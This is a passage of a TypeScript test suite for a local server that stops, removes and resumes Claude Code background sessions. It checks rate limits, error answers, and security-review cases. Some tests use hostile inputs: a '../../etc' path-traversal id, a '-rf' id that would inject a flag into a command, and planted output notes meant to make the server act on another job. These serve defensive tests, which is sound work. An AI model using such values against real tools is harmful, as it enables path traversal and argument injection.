    for (let i = 0; i < 5; i++) expect((await spawnAsPage(started, valid())).status, `spawn ${i}`).toBe(201);
    now += 20_000;
    const limited = await spawnAsPage(started, valid());
    expect(limited.status).toBe(429);
    expect(limited.headers['retry-after']).toBe('40');
    expect((limited.json as { error: string }).error).toMatch(/at most 5 sessions every 60 seconds/);
    expect(started.run.calls).toHaveLength(5);
    now += 40_000;
    expect((await spawnAsPage(started, valid())).status).toBe(201);
  });
});

describe('stop and remove', () => {
  it('runs at most 4 stop and remove commands at once, and answers 429 with Retry-After to more meanwhile', async () => {
    expect(DEFAULT_MAX_CONCURRENT_COMMANDS).toBe(4);
    const waiting: (() => void)[] = [];
    let hold = true;
    const calls: Call[] = [];
    const run = Object.assign(
      vi.fn(async (file: string, args: readonly string[], options: CommandOptions) => {
        calls.push({ file, args, options });
        if (hold) await new Promise<void>((resolve) => waiting.push(resolve));
        return exited(0);
      }),
      { calls },
    );
    const started = await start(run);
    const slow = [stopPath(BG_ID), removePath(BG_ID), stopPath(BG_ID), removePath(BG_ID)].map((path) => postAsPage(started, path));
    await vi.waitFor(() => expect(waiting).toHaveLength(4));

    for (const path of [stopPath(BG_ID), removePath(BG_ID)]) {
      const refused = await postAsPage(started, path);
      expect(refused.status).toBe(429);
      expect(refused.headers['retry-after']).toBe('1');
      expect((refused.json as { error: string }).error).toMatch(/already running 4 stop, remove, resume or open commands/);
    }
    expect(run.calls).toHaveLength(4);

    hold = false;
    for (const finish of waiting.splice(0)) finish();
    for (const res of await Promise.all(slow)) expect(res.status).toBe(200);
    expect((await postAsPage(started, stopPath(BG_ID))).status).toBe(200);
    expect(run.calls).toHaveLength(5);
  });

  it("stops a background session with claude stop and the resolved short id, in the temp directory", async () => {
    const started = await start(fakeRunner(exited(0)));
    const res = await postAsPage(started, stopPath(BG_ID));
    expect([res.status, res.json]).toEqual([200, { ok: true }]);
    expect(started.run.calls).toHaveLength(1);
    expect(started.run.calls[0]?.file).toBe('claude');
    expect(started.run.calls[0]?.args).toEqual(['stop', 'b3899da0']);
    expect(started.run.calls[0]?.options.cwd).toBe(tmpdir());
  });

  it("records pitwall's stop for the index, since claude stop leaves a done job at done (W252); not a failed stop or a remove", async () => {
    const at = Date.parse('2026-12-11T13:00:00.000Z');
    const indexer = fakeIndexer();
    const started = await start(fakeRunner(exited(0)), { now: () => at }, indexer);
    expect((await postAsPage(started, stopPath(BG_ID))).status).toBe(200);
    expect(indexer.noteStopped).toHaveBeenCalledWith(BG_ID, at);
    expect((await postAsPage(started, removePath(BG_ID))).status).toBe(200);
    expect(indexer.noteStopped).toHaveBeenCalledTimes(1);
    const refused = fakeIndexer();
    const failed = await start(fakeRunner(exited(1)), {}, refused);
    expect((await postAsPage(failed, stopPath(BG_ID))).status).toBe(409);
    expect(refused.noteStopped).not.toHaveBeenCalled();
  });

  it('removes a background session with claude rm and the short id only, never a discard or force flag', async () => {
    const started = await start(fakeRunner(exited(0)));
    const res = await postAsPage(started, removePath(BG_ID), { discardUnpushed: 'abc@wt', force: true });
    expect([res.status, res.json]).toEqual([200, { ok: true }]);
    expect(started.run.calls[0]?.args).toEqual(['rm', 'b3899da0']);
  });

  it("passes Claude Code's refusal through: claude rm keeps a worktree with unpushed commits", async () => {
    const refusal = [
      'Kept the worktree pitwall-test-wt: it has 2 unpushed commits.',
      "To discard them, run 'claude rm b3899da0 --discard-unpushed 1a2b3c@pitwall-test-wt'.",
    ].join('\n');
    const started = await start(fakeRunner(exited(1, '', `${refusal}\n`)));
    const res = await postAsPage(started, removePath(BG_ID));
    expect([res.status, res.json]).toEqual([409, { ok: false, error: refusal }]);
    expect(started.run.calls).toHaveLength(1);
  });

  it("passes claude stop's error through, or says how it exited", async () => {
    const started = await start(fakeRunner(exited(1, '', "No job matching 'b3899da0'.\n"), exited(1)));
    expect((await postAsPage(started, stopPath(BG_ID))).json).toEqual({ ok: false, error: "No job matching 'b3899da0'." });
    expect((await postAsPage(started, stopPath(BG_ID))).json).toEqual({ ok: false, error: 'claude stop exited with code 1.' });
  });

  it("answers 409 for an interactive session, an ended one included, and for a background one without a safe short id, without running anything", async () => {
    const started = await start();
    for (const id of [INTERACTIVE_ID, ENDED_ID, NO_SHORT_ID, BAD_SHORT_ID]) {
      for (const path of [stopPath(id), removePath(id)]) {
        const res = await postAsPage(started, path);
        expect(res.status, path).toBe(409);
        expect(res.json).toMatchObject({ ok: false, error: expect.any(String) });
      }
    }
    expect(started.run.calls).toEqual([]);
  });

  it("answers 404 for a session that isn't listed, 400 for an unsafe id and 503 before the first snapshot, as JSON", async () => {
    const started = await start();
    const unknown = await postAsPage(started, stopPath('55555555-5555-4555-8555-555555555555'));
    expect([unknown.status, (unknown.json as { ok: boolean }).ok]).toEqual([404, false]);
    const unsafe = await postAsPage(started, removePath('../../etc'));
    expect(unsafe.status).toBe(400);
    expect(unsafe.json).toMatchObject({ ok: false });
    const early = await start(fakeRunner(exited(0)), {}, fakeIndexer(null));
    expect((await postAsPage(early, stopPath(BG_ID))).status).toBe(503);
    expect(started.run.calls).toEqual([]);
    expect(early.run.calls).toEqual([]);
  });

  it("answers 502 when claude can't be run, and 504 when it times out", async () => {
    const started = await start(
      fakeRunner({ kind: 'failed', reason: 'not-found', message: 'claude was not found' }, { kind: 'failed', reason: 'timeout', message: "didn't finish within 30s" }),
    );
    expect((await postAsPage(started, stopPath(BG_ID))).status).toBe(502);
    const slow = await postAsPage(started, removePath(BG_ID));
    expect([slow.status, slow.json]).toEqual([504, { ok: false, error: "claude rm didn't finish within 30s." }]);
  });

  it('only answers POST', async () => {
    const started = await start();
    const res = await new Promise<number>((resolve, reject) => {
      const req = httpRequest(
        { host: '127.0.0.1', port: started.server.port, path: stopPath(BG_ID), method: 'GET', headers: { authorization: `Bearer ${started.apiKey}` }, agent: false },
        (r) => {
          r.resume();
          resolve(r.statusCode ?? 0);
        },
      );
      req.on('error', reject);
      req.end();
    });
    expect(res).toBe(404);
    expect(started.run.calls).toEqual([]);
  });
});

describe('resume (W66)', () => {
  const worker = () => join(repo, 'packages', 'worker');
  const errorOf = (res: HttpResult) => (res.json as { error: string }).error;

  it('runs claude --resume <id> --bg, with no prompt, in the directory the session started in, after a fresh claude agents', async () => {
    const order: string[] = [];
    const agents = fakeAgents();
    agents.list.mockImplementation(async () => {
      order.push('agents');
      return agents.result;
    });
    const calls: Call[] = [];
    const run = Object.assign(
      vi.fn(async (file: string, args: readonly string[], options: CommandOptions) => {
        order.push('run');
        calls.push({ file, args, options });
        return resumedOutput();
      }),
      { calls },
    );
    const started = await start(run, { agents });
    const res = await postAsPage(started, resumePath(ENDED_ID));
    expect([res.status, res.json]).toEqual([200, { ok: true, shortId: '66666666' }]);
    expect(res.headers['cache-control']).toBe('no-store');
    expect(order).toEqual(['agents', 'run']);
    expect(started.run.calls).toHaveLength(1);
    const [call] = started.run.calls;
    expect(call?.file).toBe('claude');
    expect(call?.args).toEqual(['--resume', ENDED_ID, '--bg']);
    expect(call?.options.cwd).toBe(worker());
    expect(call?.options.timeoutMs).toBe(30_000);
  });

  it("sets PWD to the directory it runs in, not pitwall's own, and scrubs the rest", async () => {
    const env = { PATH: '/usr/bin', PWD: '/Users/example/pitwall', PITWALL_TOKEN: TOKEN, CLAUDE_CODE_SESSION_ID: '99999999-9999-4999-8999-999999999999' };
    const started = await start(fakeRunner(resumedOutput()), { env });
    expect((await postAsPage(started, resumePath(ENDED_ID))).status).toBe(200);
    const [call] = started.run.calls;
    expect(call?.options.env).toEqual({ PATH: '/usr/bin', PWD: worker() });
    expect(call?.options.env.PWD).toBe(call?.options.cwd);
  });

  it('takes nothing from the request: a body naming another directory or session changes nothing', async () => {
    const started = await start(fakeRunner(resumedOutput()));
    const res = await postAsPage(started, resumePath(ENDED_ID), { cwd: outside, sessionId: ENDED_OTHER_ID, prompt: 'hello' });
    expect(res.status).toBe(200);
    expect(started.run.calls[0]?.args).toEqual(['--resume', ENDED_ID, '--bg']);
    expect(started.run.calls[0]?.options.cwd).toBe(worker());
  });

  it('records the short id for attach, the session id as resumed, and the restart for Needs you, which polls soon (W69)', async () => {
    const spawned = { add: vi.fn() };
    const resumed = { add: vi.fn() };
    const indexer = fakeIndexer();
    const at = Date.parse('2026-10-27T12:00:00.000Z');
    const started = await start(fakeRunner(resumedOutput('66666666')), { spawned, resumed, now: () => at }, indexer);
    expect((await postAsPage(started, resumePath(ENDED_ID))).status).toBe(200);
    expect(spawned.add.mock.calls).toEqual([['66666666']]);
    expect(resumed.add.mock.calls).toEqual([[ENDED_ID]]);
    // By the session id, from the resolved summary, at the resume's time. noteRestart polls soon itself.
    expect(indexer.noteRestart).toHaveBeenCalledTimes(1);
    expect(indexer.noteRestart).toHaveBeenCalledWith(ENDED_ID, at);
  });

  it('notes no restart for a resume that failed, or started a copy instead (W69)', async () => {
    for (const answer of [copyOutput('ee8a7a26'), exited(1, '', 'something broke\n'), exited(0, 'nothing useful\n')]) {
      const indexer = fakeIndexer();
      const started = await start(fakeRunner(answer), {}, indexer);
      expect((await postAsPage(started, resumePath(ENDED_ID))).status).not.toBe(200);
      expect(indexer.noteRestart).not.toHaveBeenCalled();
    }
  });

  it("answers 409 for a session that hasn't ended and isn't a background session that has stopped, without checking or running anything", async () => {
    const agents = fakeAgents();
    const started = await start(fakeRunner(resumedOutput()), { agents });
    for (const id of [BG_ID, INTERACTIVE_ID, NO_SHORT_ID]) {
      const res = await postAsPage(started, resumePath(id));
      expect(res.status, id).toBe(409);
      expect(errorOf(res)).toMatch(/Only an interactive session that has ended, or a background session that isn't running, can be resumed/);
    }
    expect(agents.list).not.toHaveBeenCalled();
    expect(started.run.calls).toEqual([]);
  });

  it('answers 409 when its directory has gone, by the snapshot or found afresh after the fresh claude agents, or now leads outside the roots', async () => {
    const agents = fakeAgents();
    const started = await start(fakeRunner(resumedOutput()), { agents });
    const missing = await postAsPage(started, resumePath(ENDED_MISSING_ID));
    expect(missing.status).toBe(409);
    expect(errorOf(missing)).toMatch(/no longer exists/);
    expect(agents.list).not.toHaveBeenCalled();
    const gone = await postAsPage(started, resumePath(ENDED_GONE_ID));
    expect(gone.status).toBe(409);
    expect(errorOf(gone)).toMatch(/doesn't exist/);
    const escape = await postAsPage(started, resumePath(ENDED_ESCAPE_ID));
    expect(escape.status).toBe(409);
    expect(errorOf(escape)).toMatch(/isn't under the root/);
    // Checked after the listing, immediately before the run (W81).
    expect(agents.list).toHaveBeenCalledTimes(2);
    expect(started.run.calls).toEqual([]);
  });

  it('answers 409 and resumes nothing when a fresh claude agents lists it, as when its terminal is open again', async () => {
    for (const listed of [agentRow(ENDED_ID), agentRow(ENDED_ID, { kind: 'background', shortId: '66666666', pid: undefined, state: 'done' })]) {
      const agents = fakeAgents({ ok: true, rows: [agentRow(ENDED_OTHER_ID), listed] });
      const indexer = fakeIndexer();
      const started = await start(fakeRunner(resumedOutput()), { agents }, indexer);
      const res = await postAsPage(started, resumePath(ENDED_ID));
      expect(res.status).toBe(409);
      expect(errorOf(res)).toMatch(/running again.*would start a copy/);
      expect(started.run.calls).toEqual([]);
      expect(indexer.pollSoon).toHaveBeenCalled();
    }
  });

  it("fails closed with 502 when the fresh claude agents fails, and resumes nothing", async () => {
    const agents = fakeAgents({ ok: false, error: 'claude agents --json --all timed out after 10s' });
    const started = await start(fakeRunner(resumedOutput()), { agents });
    const res = await postAsPage(started, resumePath(ENDED_ID));
    expect(res.status).toBe(502);
    expect(errorOf(res)).toMatch(/couldn't check that the session isn't running again, so it didn't resume it: claude agents --json --all timed out after 10s/);
    expect(started.run.calls).toEqual([]);
  });

  it('answers 409 to a second resume of the same session while the first runs, but not to another session', async () => {
    let release: (result: CommandResult) => void = () => {};
    const calls: Call[] = [];
    const run = Object.assign(
      vi.fn(async (file: string, args: readonly string[], options: CommandOptions) => {
        calls.push({ file, args, options });
        if (calls.length === 1) return new Promise<CommandResult>((resolve) => (release = resolve));
        return resumedOutput(String(args[1]).slice(0, 8));
      }),
      { calls },
    );
    const started = await start(run);
    const first = postAsPage(started, resumePath(ENDED_ID));
    await vi.waitFor(() => expect(calls).toHaveLength(1));
    const again = await postAsPage(started, resumePath(ENDED_ID));
    expect([again.status, errorOf(again)]).toEqual([409, 'pitwall is already resuming this session.']);
    expect((await postAsPage(started, resumePath(ENDED_OTHER_ID))).status).toBe(200);
    release(resumedOutput());
    expect((await first).status).toBe(200);
    // Free again once the first has answered.
    expect((await postAsPage(started, resumePath(ENDED_ID))).status).toBe(200);
    expect(calls).toHaveLength(3);
  });

  it('shares the limit of 4 with stop and remove, and answers 429 with Retry-After past it', async () => {
    const waiting: (() => void)[] = [];
    let hold = true;
    const calls: Call[] = [];
    const run = Object.assign(
      vi.fn(async (file: string, args: readonly string[], options: CommandOptions) => {
        calls.push({ file, args, options });
        if (hold) await new Promise<void>((resolve) => waiting.push(resolve));
        return args[0] === '--resume' ? resumedOutput() : exited(0);
      }),
      { calls },
    );
    const started = await start(run);
    const slow = [stopPath(BG_ID), removePath(BG_ID), stopPath(BG_ID), resumePath(ENDED_ID)].map((path) => postAsPage(started, path));
    await vi.waitFor(() => expect(waiting).toHaveLength(4));
    for (const path of [resumePath(ENDED_OTHER_ID), stopPath(BG_ID)]) {
      const refused = await postAsPage(started, path);
      expect(refused.status, path).toBe(429);
      expect(refused.headers['retry-after']).toBe('1');
      expect(errorOf(refused)).toMatch(/already running 4 stop, remove, resume or open commands/);
    }
    hold = false;
    for (const finish of waiting.splice(0)) finish();
    for (const res of await Promise.all(slow)) expect(res.status).toBe(200);
    expect((await postAsPage(started, resumePath(ENDED_OTHER_ID))).status).toBe(200);
    expect(calls).toHaveLength(5);
  });

  it('stops and then removes the copy Claude Code started in place of a resume with no message, and says nothing changed (W196)', async () => {
    const spawned = { add: vi.fn() };
    const resumed = { add: vi.fn() };
    const diagnostics = { resumeCopy: vi.fn() };
    const indexer = fakeIndexer();
    const started = await start(fakeRunner(copyOutput('ee8a7a26'), exited(0), exited(0)), { spawned, resumed, diagnostics }, indexer);
    const res = await postAsPage(started, resumePath(ENDED_ID));
    expect(res.status).toBe(409);
    expect(res.json).toEqual({
      ok: false,
      error:
        "Not resumed: it's open in another Claude Code process, so Claude Code started a copy, which pitwall stopped and removed, so nothing changed. Close it there, then resume it here.",
      copyRemoved: true,
      details: 'note: session 66666666 is open in another Claude Code process, so this started a copy as ee8a7a26. The original conversation is unchanged.',
    });
    // The resume, then the stop and the remove of the copy by the id the note named, never the session's own.
    expect(started.run.calls.map((call) => call.args)).toEqual([expect.arrayContaining(['--resume']), ['stop', 'ee8a7a26'], ['rm', 'ee8a7a26']]);
    expect(spawned.add).not.toHaveBeenCalled();
    expect(resumed.add).not.toHaveBeenCalled();
    // Once on the note, and once after the stop and the remove, so the removed copy leaves the list at once.
    expect(indexer.pollSoon).toHaveBeenCalledTimes(2);
    expect(diagnostics.resumeCopy.mock.calls).toEqual([[{ sessionId: ENDED_ID, copy: 'ee8a7a26', outcome: 'removed' }]]);
  });

  it("says the copy is still there when its stop or remove fails, and doesn't remove a copy it couldn't stop (W196)", async () => {
    for (const [answers, verb, calls] of [
      [[exited(1, '', 'no such session')], 'stop', 2],
      [[exited(0), exited(1, '', 'busy')], 'remove', 3],
    ] as const) {
      const spawned = { add: vi.fn() };
      const diagnostics = { resumeCopy: vi.fn() };
      const started = await start(fakeRunner(copyOutput('ee8a7a26'), ...answers), { spawned, diagnostics });
      const res = await postAsPage(started, resumePath(ENDED_ID));
      expect(res.status, verb).toBe(409);
      expect(res.json, verb).toMatchObject({ ok: false, copyShortId: 'ee8a7a26' });
      expect(res.json, verb).not.toHaveProperty('copyRemoved');
      expect(errorOf(res), verb).toContain(`as ee8a7a26, and pitwall couldn't ${verb} it, so the copy is still there`);
      expect(started.run.calls, verb).toHaveLength(calls);
      expect(spawned.add.mock.calls, verb).toEqual([['ee8a7a26']]);
      expect(diagnostics.resumeCopy.mock.calls[0]?.[0], verb).toMatchObject({ outcome: 'remove-failed' });
    }
  });

  it("leaves a copy whose short id isn't safe to act on, and says so, without the id (W196)", async () => {
    const diagnostics = { resumeCopy: vi.fn() };
    const started = await start(fakeRunner(exited(0, 'backgrounded · -rf\n', 'note: session 66666666 is open in another Claude Code process, so this started a copy as -rf. The original conversation is unchanged.\n')), { diagnostics });
    const res = await postAsPage(started, resumePath(ENDED_ID));
    expect(res.status).toBe(409);
    expect(res.json).not.toHaveProperty('copyShortId');
    expect(res.json).not.toHaveProperty('copyRemoved');
    expect(errorOf(res)).toMatch(/^Not resumed: .*its id isn't one pitwall would act on, so the copy is still there/);
    expect(started.run.calls.map((call) => call.args[0])).toEqual(['--resume']);
    expect(diagnostics.resumeCopy.mock.calls).toEqual([[{ sessionId: ENDED_ID, outcome: 'kept-unsafe' }]]);
  });

  it("answers 422 with Claude Code's message and a hint for an untrusted workspace, and never trusts it", async () => {
    const dir = join(repo, 'packages', 'worker');
    const message = `Workspace not trusted. Run \`claude\` in ${dir} once and accept the trust prompt, then retry.\n`;
    const started = await start(fakeRunner(exited(1, '', message)));
    const res = await postAsPage(started, resumePath(ENDED_ID));
    expect(res.status).toBe(422);
    expect(res.json).toEqual({ ok: false, error: message.trim(), hint: `cd ${dir} && claude` });
    expect(started.run.calls.map((call) => call.args[0])).toEqual(['--resume']);
  });

  it("answers 422 with no hint for a directory whose path has a ' or \\, and Claude Code's message alone (W87)", async () => {
    const backslash = 'dddddddd-dddd-4ddd-8ddd-dddddddddddd';
    for (const [id, name] of [[ENDED_QUOTED_ID, "it's a dir"], [backslash, 'back\\slash']] as const) {
      const dir = join(root, name);
      const line = `Workspace not trusted. Run \`claude\` in ${dir} once and accept the trust prompt, then retry.`;
      const started = await start(fakeRunner(exited(1, '', `${line}\n`)), {}, fakeIndexer(snapshotWith(ended(backslash, join(root, 'back\\slash')))));
      const res = await postAsPage(started, resumePath(id));
      expect(res.status, name).toBe(422);
      expect(res.json, name).toEqual({ ok: false, error: line });
      expect(started.run.calls.map((call) => call.args[0]), name).toEqual(['--resume']);
    }
  });

  it("answers 502 with Claude Code's first error line, or how it exited, or when it reported no id", async () => {
    const started = await start(
      fakeRunner(exited(1, '', `No conversation found with session ID: ${ENDED_ID}\n    at somewhere\n`), exited(2), exited(0, 'Resumed something\n')),
    );
    const first = await postAsPage(started, resumePath(ENDED_ID));
    expect([first.status, first.json]).toEqual([502, { ok: false, error: `No conversation found with session ID: ${ENDED_ID}` }]);
    const second = await postAsPage(started, resumePath(ENDED_ID));
    expect(second.json).toEqual({ ok: false, error: 'claude --resume exited with code 2.' });
    const third = await postAsPage(started, resumePath(ENDED_ID));
    expect(third.status).toBe(502);
    expect(errorOf(third)).toMatch(/didn't report the resumed session's id: Resumed something/);
  });

  it("answers 502 when claude can't be run, and 504 when it times out", async () => {
    const started = await start(
      fakeRunner({ kind: 'failed', reason: 'not-found', message: 'claude was not found' }, { kind: 'failed', reason: 'timeout', message: "didn't finish within 30s" }),
    );
    expect((await postAsPage(started, resumePath(ENDED_ID))).json).toEqual({ ok: false, error: "Couldn't run claude: claude was not found." });
    const slow = await postAsPage(started, resumePath(ENDED_ID));
    expect(slow.status).toBe(504);
    expect(errorOf(slow)).toMatch(/claude --resume didn't finish within 30s\. The session may still appear/);
  });

  it("answers 404 for a session that isn't listed, 400 for an unsafe id and 503 before the first snapshot, without running anything", async () => {
    const agents = fakeAgents();
    const started = await start(fakeRunner(resumedOutput()), { agents });
    expect((await postAsPage(started, resumePath('dddddddd-dddd-4ddd-8ddd-dddddddddddd'))).status).toBe(404);
    expect((await postAsPage(started, resumePath('../../etc'))).status).toBe(400);
    const early = await start(fakeRunner(resumedOutput()), { agents }, fakeIndexer(null));
    expect((await postAsPage(early, resumePath(ENDED_ID))).status).toBe(503);
    expect(agents.list).not.toHaveBeenCalled();
    expect(started.run.calls).toEqual([]);
    expect(early.run.calls).toEqual([]);
  });
});

describe("resume a background session that isn't running (W107)", () => {
  const STOPPED_ID = '99999999-9999-4999-8999-999999999999';
  const errorOf = (res: HttpResult) => (res.json as { error: string }).error;
  /** A stopped job, as `claude stop` leaves one: no process, its row still listed. */
  const stopped = (overrides: Partial<SessionSummary> = {}) =>
    session({ sessionId: STOPPED_ID, shortId: '99999999', name: 'pitwall-test-stopped', alive: false, finished: true, state: 'stopped', ...overrides });
  const ownRow = (overrides: Partial<AgentRow> = {}) => agentRow(STOPPED_ID, { kind: 'background', shortId: '99999999', pid: undefined, state: 'stopped', ...overrides });
  /** What Claude Code printed for one on 2.1.312: it woke the job in place, under its own short id. */
  const woken = exited(
    0,
    `note: woke session 99999999 with its saved options (--name, --model).\nbackgrounded · 99999999 · pitwall-test-stopped (idle — send a prompt to start)\n  claude attach 99999999\n`,
  );

  it('runs claude --resume <id> --bg in its directory, after a fresh claude agents that lists its row with no process', async () => {
    const agents = fakeAgents({ ok: true, rows: [ownRow()] });
    const indexer = fakeIndexer(snapshotWith(stopped()));
    const started = await start(fakeRunner(woken), { agents }, indexer);
    const res = await postAsPage(started, resumePath(STOPPED_ID));
    expect([res.status, res.json]).toEqual([200, { ok: true, shortId: '99999999' }]);
    expect(agents.list).toHaveBeenCalledTimes(1);
    expect(started.run.calls.map((call) => [call.args, call.options.cwd])).toEqual([[['--resume', STOPPED_ID, '--bg'], repo]]);
    expect(indexer.noteRestart).toHaveBeenCalledWith(STOPPED_ID, expect.any(Number));
  });

  it('wakes it without --plugin-dir, since any flag makes Claude Code start a copy instead (W197 review, F1)', async () => {
    const agents = fakeAgents({ ok: true, rows: [ownRow()] });
    const started = await start(fakeRunner(woken), { agents, pluginDir: '/opt/pitwall/plugin' }, fakeIndexer(snapshotWith(stopped())));
    expect((await postAsPage(started, resumePath(STOPPED_ID))).status).toBe(200);
    expect(started.run.calls.map((call) => call.args)).toEqual([['--resume', STOPPED_ID, '--bg']]);
  });

  it('answers 409 and runs nothing when the listing gives it a process, an interactive row, or no row at all', async () => {
    for (const rows of [[ownRow({ pid: 7777, status: 'idle' })], [ownRow(), agentRow(STOPPED_ID)], [] as AgentRow[]]) {
      const agents = fakeAgents({ ok: true, rows });
      const started = await start(fakeRunner(woken), { agents }, fakeIndexer(snapshotWith(stopped())));
      const res = await postAsPage(started, resumePath(STOPPED_ID));
      expect(res.status).toBe(409);
      expect(errorOf(res)).toMatch(rows.length === 0 ? /no longer lists it/ : /running again/);
      expect(started.run.calls).toEqual([]);
    }
  });

  it('answers 409 for a running background session, one whose id is no UUID, or one with a pid, without checking anything', async () => {
    for (const each of [stopped({ alive: true, pid: 7777 }), stopped({ sessionId: 'deploy' }), stopped({ pid: 7777 })]) {
      const agents = fakeAgents({ ok: true, rows: [ownRow()] });
      const started = await start(fakeRunner(woken), { agents }, fakeIndexer(snapshotWith(each)));
      const res = await postAsPage(started, resumePath(each.sessionId));
      expect(res.status).toBe(409);
      expect(agents.list).not.toHaveBeenCalled();
      expect(started.run.calls).toEqual([]);
    }
  });

  it("wakes a /clear'ed job shown under its latest session by the id claude agents lists, and keys the restart by the latest (W245)", async () => {
    const LATEST = '99999999-9999-4999-8999-000000000002';
    const agents = fakeAgents({ ok: true, rows: [ownRow()] });
    const indexer = fakeIndexer(snapshotWith(stopped({ sessionId: LATEST, listedSessionId: STOPPED_ID })));
    const started = await start(fakeRunner(woken), { agents, pluginDir: '/opt/pitwall/plugin' }, indexer);
    const res = await postAsPage(started, resumePath(LATEST));
    expect([res.status, res.json]).toEqual([200, { ok: true, shortId: '99999999' }]);
    // `--resume <first id>` wakes the job, which goes on in its latest session; the latest isn't known to (W197's F1).
    expect(started.run.calls.map((call) => call.args)).toEqual([['--resume', STOPPED_ID, '--bg']]);
    expect(indexer.noteRestart).toHaveBeenCalledWith(LATEST, expect.any(Number));
  });

  it("answers 409 for a /clear'ed job that woke since the poll, listed under its latest session with a process (W245)", async () => {
    const LATEST = '99999999-9999-4999-8999-000000000002';
    const agents = fakeAgents({ ok: true, rows: [agentRow(LATEST, { kind: 'background', shortId: '99999999', pid: 7777, status: 'busy', state: 'working' })] });
    const started = await start(fakeRunner(woken), { agents }, fakeIndexer(snapshotWith(stopped({ sessionId: LATEST, listedSessionId: STOPPED_ID }))));
    const res = await postAsPage(started, resumePath(LATEST));
    expect(res.status).toBe(409);
    expect(errorOf(res)).toMatch(/running again/);
    expect(started.run.calls).toEqual([]);
  });

  describe("H1: a copy's id comes only from Claude Code's own note, and names no job that existed before (security review, 2026-12-12)", () => {
    const OTHER_ID = '4d1f2c63-0000-4000-8000-000000000000';
    // Another background job, which a name or a planted note must never get pitwall to stop or remove.
    const victim = () => agentRow(OTHER_ID, { kind: 'background', shortId: '4d1f2c63', pid: undefined, state: 'stopped', name: 'pitwall-test-victim' });

    it("wakes a stopped job named `x started a copy as <another job's id>` and stops nothing", async () => {
      const name = 'fix started a copy as 4d1f2c63';
      const agents = fakeAgents({ ok: true, rows: [ownRow({ name }), victim()] });
      const diagnostics = { resumeCopy: vi.fn() };
      const named = exited(0, `note: woke session 99999999 with its saved options (--name).\nbackgrounded · 99999999 · ${name} (idle — send a prompt to start)\n`);
      const started = await start(fakeRunner(named, exited(0), exited(0)), { agents, diagnostics }, fakeIndexer(snapshotWith(stopped())));
      const res = await postAsPage(started, resumePath(STOPPED_ID));
      expect(res.status).toBe(200);
      expect(res.json).toEqual({ ok: true, shortId: '99999999' });
      expect(started.run.calls.map((call) => call.args[0])).toEqual(['--resume']);
      expect(diagnostics.resumeCopy).not.toHaveBeenCalled();
    });

    it('never reads a note line on stdout as the copy note', async () => {
      const agents = fakeAgents({ ok: true, rows: [ownRow(), victim()] });
      const planted = exited(0, 'note: session 99999999 is open in another Claude Code process, so this started a copy as 4d1f2c63. The original conversation is unchanged.\nbackgrounded · 99999999 · pitwall-test-stopped (idle — send a prompt to start)\n');
      const started = await start(fakeRunner(planted, exited(0), exited(0)), { agents }, fakeIndexer(snapshotWith(stopped())));
      const res = await postAsPage(started, resumePath(STOPPED_ID));
      expect(res.status).toBe(200);
      expect(started.run.calls.map((call) => call.args[0])).toEqual(['--resume']);
    });

    it('keeps a copy whose id the listing before the resume already had, as a short id or a name', async () => {
      for (const rows of [[ownRow(), victim()], [ownRow(), agentRow(OTHER_ID, { kind: 'background', shortId: 'abcdef01', pid: undefined, state: 'stopped', name: '4d1f2c63' })]]) {
        const diagnostics = { resumeCopy: vi.fn() };
        const spawned = { add: vi.fn() };
        const started = await start(fakeRunner(copyOutput('4d1f2c63', '99999999'), exited(0), exited(0)), { agents: fakeAgents({ ok: true, rows }), diagnostics, spawned }, fakeIndexer(snapshotWith(stopped())));
        const res = await postAsPage(started, resumePath(STOPPED_ID));
        expect(res.status).toBe(409);
        expect(res.json).not.toHaveProperty('copyRemoved');
        expect(res.json).not.toHaveProperty('copyShortId');
        expect(started.run.calls.map((call) => call.args[0])).toEqual(['--resume']);
        expect(spawned.add).not.toHaveBeenCalled();
        expect(diagnostics.resumeCopy.mock.calls[0]?.[0]).toMatchObject({ outcome: 'kept-unsafe' });
      }
    });

    it("keeps a copy whose note id isn't 8 hex digits, or isn't the id the same run's backgrounded line gave", async () => {
      const mismatched = exited(0, 'backgrounded · aaaaaaaa (idle — send a prompt to start)\n', 'note: session 99999999 is open in another Claude Code process, so this started a copy as bbbbbbbb. The original conversation is unchanged.\n');
      for (const output of [copyOutput('deploy-1', '99999999'), copyOutput('EE8A7A26', '99999999'), mismatched]) {
        const diagnostics = { resumeCopy: vi.fn() };
        const started = await start(fakeRunner(output, exited(0), exited(0)), { agents: fakeAgents({ ok: true, rows: [ownRow()] }), diagnostics }, fakeIndexer(snapshotWith(stopped())));
        const res = await postAsPage(started, resumePath(STOPPED_ID));
        expect(res.status).toBe(409);
        expect(res.json).not.toHaveProperty('copyRemoved');
        expect(started.run.calls.map((call) => call.args[0])).toEqual(['--resume']);
        expect(diagnostics.resumeCopy.mock.calls[0]?.[0]).toMatchObject({ outcome: 'kept-unsafe' });
      }
    });
  });

  describe("L-a: a copy's id names no job in any listed row, nor the resumed session's own id prefix (re-review, 2026-12-12)", () => {
    const keptUnsafe = async (started: Awaited<ReturnType<typeof start>>, diagnostics: { resumeCopy: ReturnType<typeof vi.fn> }, target: string) => {
      const res = await postAsPage(started, resumePath(target));
      expect(res.status).toBe(409);
      expect(res.json).not.toHaveProperty('copyRemoved');
      expect(res.json).not.toHaveProperty('copyShortId');
      // The resume only: no stop, no remove.
      expect(started.run.calls.map((call) => call.args[0])).toEqual(['--resume']);
      expect(diagnostics.resumeCopy.mock.calls[0]?.[0]).toMatchObject({ outcome: 'kept-unsafe' });
    };

    it("stops nothing when the copy's id is a row's short id that parseAgentRows() skipped, such as an unknown kind", async () => {
      const raw = { sessionId: '4d1f2c63-0000-4000-8000-000000000000', kind: 'future-kind', id: 'deadbeef', name: 'pitwall-test-future', cwd: '/tmp', startedAt: '2026-12-12T00:00:00.000Z' };
      const listing = await createAgentsSource({ claudeBin: 'claude-test', run: async () => JSON.stringify([raw]), cwd: '/tmp', timeoutMs: 1000 }).list();
      if (!listing.ok) throw new Error(listing.error);
      expect(listing.rows).toEqual([]);
      const agents = fakeAgents({ ...listing, rows: [ownRow()] });
      const diagnostics = { resumeCopy: vi.fn() };
      const started = await start(fakeRunner(copyOutput('deadbeef', '99999999'), exited(0), exited(0)), { agents, diagnostics }, fakeIndexer(snapshotWith(stopped())));
      await keptUnsafe(started, diagnostics, STOPPED_ID);
    });

    it("stops nothing when the copy's id is the resumed session's own session id prefix, which an ended session's resumed job takes (spike 006, finding 2)", async () => {
      const diagnostics = { resumeCopy: vi.fn() };
      const started = await start(fakeRunner(copyOutput('66666666', '66666666'), exited(0), exited(0)), { diagnostics });
      await keptUnsafe(started, diagnostics, ENDED_ID);
    });

